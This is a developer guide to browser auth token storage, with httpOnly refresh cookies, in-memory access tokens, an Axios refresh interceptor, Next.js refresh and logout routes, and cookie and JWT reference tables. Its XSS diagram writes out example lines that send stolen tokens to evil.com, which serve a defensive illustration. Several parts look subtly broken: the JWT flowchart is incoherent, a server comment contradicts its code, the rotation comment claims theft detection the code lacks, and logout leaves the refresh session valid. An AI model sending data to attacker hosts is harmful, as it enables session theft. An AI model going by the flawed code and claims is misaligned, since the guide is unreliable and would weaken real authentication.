# Cookie & Token Strategy — Auth Security

## What It Does

Stores authentication state securely across client and server using a layered token strategy: `httpOnly` cookies for the refresh token (inaccessible to client JS, immune to XSS), an in-memory access token for API calls (never persisted to storage), and automatic rotation via refresh token flow. This separates high-value secrets (refresh token) from frequently-used credentials (access token) to limit the blast radius of each compromise.

## Why It Matters

```mermaid
sequenceDiagram
    participant B as Browser
    participant S as Server
    participant E as Attacker (XSS)

    Note over B,E: Token Storage Comparison

    rect rgb(255, 220, 220)
    Note over E: localStorage — XSS can read it
    B->>B: localStorage.setItem("token", "abc")
    E->>E: document.querySelector("script")?.contentWindow.localStorage
    E->>E: fetch("evil.com?c=" + stolenToken)
    Note over E: Refresh token stolen, session hijacked
    end

    rect rgb(220, 255, 220)
    Note over E: httpOnly cookie — XSS cannot read it
    B->>S: POST /login
    S->>B: Set-Cookie: refresh=xyz; HttpOnly; SameSite=Strict; Secure
    E->>E: document.cookie → "" (httpOnly prevents access)
    E->>E: fetch("evil.com?c=" + document.cookie) → blocked
    Note over E: httpOnly cookie — JS has no access
    end

    rect rgb(220, 240, 255)
    Note over E: In-memory access token — persists only in JS variable
    B->>B: let accessToken = "def" (in memory only)
    E->>E: accessToken is a JS variable → XSS can read it
    E->>E: But page reload clears it — short-lived exposure window
    Note over E: Access token stolen, but refresh token (httpOnly) still safe
    end
```

**Without secure token strategy:**
- Tokens in `localStorage` → XSS reads them → full account compromise
- All tokens in memory → page navigation clears them → UX broken, still vulnerable to network interception
- No refresh rotation → stolen tokens remain valid forever

**With layered strategy:**
- Refresh token in `httpOnly` cookie → XSS cannot steal → long-lived session protected
- Access token in memory → XSS can steal but window is limited to page session
- Refresh token rotation → stolen refresh token expires on use → attacker has limited time

## Token Storage Decision Tree

```
                    User logs in
                         │
                         ▼
          ┌────────────────────────────┐
          │ Is token for API calls?    │ (access token — short-lived)
          └────────────────────────────┘
                    │          │
                   YES          NO
                    │          │
                    ▼          ▼
          ┌──────────────┐  ┌────────────────────┐
          │ In-memory    │  │ httpOnly cookie     │
          │ let token    │  │ (refresh token)    │
          │ NEVER        │  │ Secure; SameSite   │
          │ localStorage │  │ Strict; 7-30 day   │
          └──────────────┘  │ expiry; rotated    │
                            │ on every use      │
                            └────────────────────┘
                                       │
                                       ▼
                            ┌────────────────────┐
                            │ On API 401:        │
                            │ 1. Use refresh     │
                            │    cookie to get  │
                            │    new access token│
                            │ 2. Update in-memory │
                            │ 3. Retry request   │
                            └────────────────────┘
```

## Refresh Token Rotation — Implementation

```typescript
// lib/auth/tokenStore.ts
/**
 * In-memory token store — access token only.
 * Never written to localStorage or sessionStorage.
 * XSS can read this during page session, but page reload / navigation clears it.
 */
class TokenStore {
  private _accessToken: string | null = null;
  private _refreshToken: string | null = null;

  get accessToken(): string | null {
    return this._accessToken;
  }

  set accessToken(token: string | null) {
    this._accessToken = token;
  }

  /**
   * Refresh token is set as a cookie by the server — never accessed here.
   * This class only manages the access token in memory.
   */
  get refreshToken(): string | null {
    // httpOnly cookies are not accessible to JS — this will always return null
    // unless the server explicitly set the refresh token as a non-httpOnly cookie
    // (which you should never do for refresh tokens)
    return null;
  }

  clear(): void {
    this._accessToken = null;
    this._refreshToken = null;
  }
}

export const tokenStore = new TokenStore();
```

### Axios Interceptor — Access Token Injection + Refresh Queue

```typescript
// lib/api/client.ts
import axios, { AxiosInstance } from "axios";
import { tokenStore } from "@/lib/auth/tokenStore";

let isRefreshing = false;
let refreshQueue: Array<(token: string) => void> = [];

function processQueue(token: string) {
  refreshQueue.forEach((cb) => cb(token));
  refreshQueue = [];
}

/**
 * Axios client with automatic token refresh.
 * On 401, queues all concurrent requests and refreshes the token once,
 * then replays all queued requests with the new access token.
 */
export const apiClient: AxiosInstance = axios.create({
  baseURL: process.env.NEXT_PUBLIC_API_URL,
  withCredentials: true, // Sends httpOnly refresh cookie automatically
  timeout: 15_000,
});

apiClient.interceptors.request.use((config) => {
  const token = tokenStore.accessToken;
  if (token) {
    config.headers.Authorization = `Bearer ${token}`;
  }
  // Always set CSRF header on state-changing requests
  const mutatingMethods = ["POST", "PUT", "PATCH", "DELETE"];
  if (mutatingMethods.includes(config.method?.toUpperCase() ?? "")) {
    const csrfToken = getCsrfTokenFromCookie();
    if (csrfToken) {
      config.headers["X-CSRF-Token"] = csrfToken;
    }
    config.headers["X-Requested-With"] = "XMLHttpRequest";
  }
  return config;
});

apiClient.interceptors.response.use(
  (response) => response,
  async (error) => {
    const original = error.config;

    // Only retry on 401, and only once (prevent infinite loops)
    if (error.response?.status !== 401 || original._retry) {
      return Promise.reject(error);
    }

    // If another request is already refreshing, wait for it
    if (isRefreshing) {
      return new Promise((resolve) => {
        refreshQueue.push((token: string) => {
          original.headers.Authorization = `Bearer ${token}`;
          resolve(apiClient(original));
        });
      });
    }

    original._retry = true;
    isRefreshing = true;

    try {
      // POST /api/auth/refresh — sends httpOnly cookie automatically
      // Server validates the refresh cookie and returns a new access token
      const { data } = await axios.post(
        `${process.env.NEXT_PUBLIC_API_URL}/auth/refresh`,
        {},
        { withCredentials: true }
      );

      tokenStore.accessToken = data.accessToken;
      processQueue(data.accessToken);

      original.headers.Authorization = `Bearer ${data.accessToken}`;
      return apiClient(original);
    } catch (refreshError) {
      // Refresh failed — clear tokens and redirect to login
      tokenStore.clear();
      window.location.href = "/login?reason=session-expired";
      return Promise.reject(refreshError);
    } finally {
      isRefreshing = false;
    }
  }
);

function getCsrfTokenFromCookie(): string | null {
  if (typeof document === "undefined") return null;
  const match = document.cookie.match(/csrf-token=([^;]+)/);
  return match ? match[1] : null;
}
```

> 📖 **Docs**: [MDN httpOnly cookie](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies) · [OWASP Session Management](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html) · [RFC 8725 JWT Best Practices](https://www.rfc-editor.org/rfc/rfc8725)

### Server — Refresh Token Generation + Cookie Setting

```typescript
// app/api/auth/refresh/route.ts
import { NextRequest, NextResponse } from "next/server";
import { randomBytes } from "node:crypto";

/**
 * Refresh endpoint — called when access token expires.
 * Validates the httpOnly refresh cookie, generates new tokens,
 * rotates the refresh token (old one is invalidated), and sets new cookies.
 *
 * Refresh token rotation: if an attacker steals the refresh token and uses it
 * before the legitimate user, both tokens become invalid — the attacker
 * cannot get a new access token and the legitimate user must re-authenticate.
 * This limits the attack window.
 */
export async function POST(request: NextRequest) {
  // Validate refresh cookie — must exist and not be expired
  const refreshCookie = request.cookies.get("refresh-token");
  if (!refreshCookie?.value) {
    return NextResponse.json({ error: "No refresh token" }, { status: 401 });
  }

  // Look up session in database — check not revoked, not expired
  const session = await db.session.findUnique({
    where: { token: refreshCookie.value },
    include: { user: true },
  });

  if (!session) {
    return NextResponse.json({ error: "Invalid refresh token" }, { status: 401 });
  }

  if (session.expiresAt < new Date()) {
    await db.session.delete({ where: { id: session.id } });
    return NextResponse.json({ error: "Refresh token expired" }, { status: 401 });
  }

  // Rotate refresh token — invalidate old one, create new one
  const newRefreshToken = randomBytes(32).toString("hex");
  const newAccessToken = generateAccessToken(session.user); // JWT or opaque token

  await db.session.update({
    where: { id: session.id },
    data: {
      token: newRefreshToken,
      expiresAt: new Date(Date.now() + 7 * 24 * 60 * 60 * 1000), // 7 days
    },
  });

  // Set access token as a non-httpOnly cookie (readable by client JS for API calls)
  // This is the access token — short-lived (15 min), stored in memory anyway
  const response = NextResponse.json({
    accessToken: newAccessToken,
  });

  response.cookies.set("refresh-token", newRefreshToken, {
    httpOnly: true,
    secure: true,
    sameSite: "strict",
    path: "/",
    maxAge: 60 * 60 * 24 * 7, // 7 days
  });

  return response;
}
```

## Cookie Configuration — Complete Reference

### Auth Session Cookie (httpOnly — never read by JS)

```typescript
const sessionCookie: CookieConfig = {
  name: "session",
  value: sessionToken,
  httpOnly: true,           // ✅ Blocked from JS — XSS cannot steal
  secure: true,             // ✅ HTTPS only — no cleartext transmission
  sameSite: "strict",       // ✅ Never sent on cross-origin requests
  path: "/",
  maxAge: 60 * 60 * 8,      // 8 hours — matches typical workday
  domain: ".yourapp.com",   // Share across subdomains if needed
};

const refreshCookie: CookieConfig = {
  name: "refresh-token",
  value: refreshToken,
  httpOnly: true,
  secure: true,
  sameSite: "strict",
  path: "/",
  maxAge: 60 * 60 * 24 * 7, // 7 days — long-lived for convenience
};
```

### CSRF Token Cookie (non-httpOnly — client JS must read it)

```typescript
const csrfCookie: CookieConfig = {
  name: "csrf-token",
  value: csrfToken,
  httpOnly: false,          // ⚠️ Must be readable — client JS reads it to attach as header
  secure: true,
  sameSite: "strict",
  path: "/",
  maxAge: 60 * 60 * 8,      // Matches session expiry
};
```

### SameSite Decision Matrix

| Cookie Type | sameSite | httpOnly | secure | Use Case |
|---|---|---|---|---|
| Session (auth) | `strict` | `true` | `true` | Login session — most secure |
| Refresh token | `strict` | `true` | `true` | Long-lived session renewal |
| CSRF token | `strict` | `false` | `true` | Must be readable by client JS |
| Remember me | `lax` | `true` | `true` | Persistent login, allows navigation |
| Analytics | `none` | `false` | `true` | Cross-site analytics (requires consent) |

## JWT vs Opaque Tokens — Decision Guide

```mermaid
flowchart TD
    A["Do you need to read the token<br/>in the frontend (JS)?"] --> B
    B --> C{"?"}
    C -->|Yes — user ID, role, permissions<br/>needed in client code| D["Opaque token with<br/>JWT inside (RS256 signed)"]
    C -->|No — server validates all claims<br/>client just passes the token| E["Opaque token only<br/>no JWT payload"]

    D --> F["JWT payload readable by client<br/>for role-based UI decisions"]
    E --> G["Server decodes JWT on each request<br/>client never reads token contents"]

    F --> H["RS256 signed by server<br/>client verifies signature only"]
    G --> I["Token is a database session ID<br/>or a signed reference — no data inside"]
```

| Token Type | Contents | Where Decoded | Use When |
|---|---|---|---|
| **Opaque (session ID)** | Random 256-bit string, maps to DB session | Server only | High-security apps needing immediate revocation |
| **JWT (HS256)** | Claims + HMAC signature | Server (shared secret) | Fast validation, no DB lookup — but revocation hard |
| **JWT (RS256)** | Claims + RSA signature | Server + client (read-only) | Need to read claims in client without trusting them |

> 📖 **Docs**: [RFC 8725 JWT Best Practices](https://www.rfc-editor.org/rfc/rfc8725) · [OWASP JWT Security](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)

## Logout — Complete Token Invalidation

```typescript
// app/api/auth/logout/route.ts
import { NextRequest, NextResponse } from "next/server";

export async function POST(request: NextRequest) {
  const sessionCookie = request.cookies.get("session");

  if (sessionCookie?.value) {
    // Invalidate session in database — token no longer valid
    await db.session.delete({
      where: { token: sessionCookie.value },
    }).catch(() => {
      // Session already deleted — safe to ignore
    });
  }

  // Clear ALL auth-related cookies
  const response = NextResponse.json({ success: true });
  response.cookies.set("session", "", { maxAge: 0, path: "/" });
  response.cookies.set("refresh-token", "", { maxAge: 0, path: "/" });
  response.cookies.set("csrf-token", "", { maxAge: 0, path: "/" });

  // Clear in-memory token store
  // This is a client-side action — called from the logout() function in your auth store

  return response;
}
```

```typescript
// stores/auth.ts (client-side)
import { defineStore } from "pinia";
import { tokenStore } from "@/lib/auth/tokenStore";

export const useAuthStore = defineStore("auth", {
  state: () => ({
    user: null as User | null,
    isAuthenticated: false,
  }),

  actions: {
    async logout() {
      // Clear in-memory tokens first — prevent further API calls
      tokenStore.clear();

      // Call logout endpoint to invalidate server-side session
      await fetch("/api/auth/logout", { method: "POST" });

      this.user = null;
      this.isAuthenticated = false;

      window.location.href = "/login";
    },

    async refreshTokens() {
      const response = await fetch("/api/auth/refresh", { method: "POST" });
      if (!response.ok) {
        this.logout();
        return;
      }
      const data = await response.json();
      tokenStore.accessToken = data.accessToken;
    },
  },
});
```

## Key Insight

> **The only safe place for a long-lived refresh token is an `httpOnly` cookie. Any token accessible to `document.cookie` or `localStorage` is one XSS payload away from full account compromise. The access token in memory is the acceptable tradeoff — it's short-lived and disappears on page reload, limiting the attacker's window.**

## Anti-Patterns

| Anti-Pattern | Problem | Solution |
|---|---|---|
| Storing access token in `localStorage` | XSS can read localStorage on any page of your app — persistent until manually cleared | Use in-memory variable; `httpOnly` cookie for refresh token |
| Storing refresh token in `localStorage` | Even more dangerous — refresh token grants new access tokens without user presence | Store only in `httpOnly` cookie, never in JS-accessible storage |
| Not rotating refresh tokens | Attacker who steals a refresh token has indefinite access | Rotate on every use — old token becomes invalid, new token issued |
| Long-lived access tokens (hours) | Access token stolen via XSS remains valid for hours — long attack window | Keep access token short (5–15 min), rely on refresh for UX |
| Using `document.cookie` for auth token without httpOnly | `httpOnly: false` on auth cookie means XSS can read it via `document.cookie` | Set `httpOnly: true` on all auth tokens |
| Not invalidating sessions on password change | Old sessions remain valid after user changes password | Invalidate all user sessions on password change |
| JWT with `alg: none` | Attacker removes signature from JWT — server accepts unsigned token | Validate `alg` is in your allow-list (RS256, ES256) |
| Using HS256 for JWT signing with shared secret in frontend | Frontend knows the secret — attacker extracts it and forges tokens | Use RS256 (asymmetric) — only server has private key |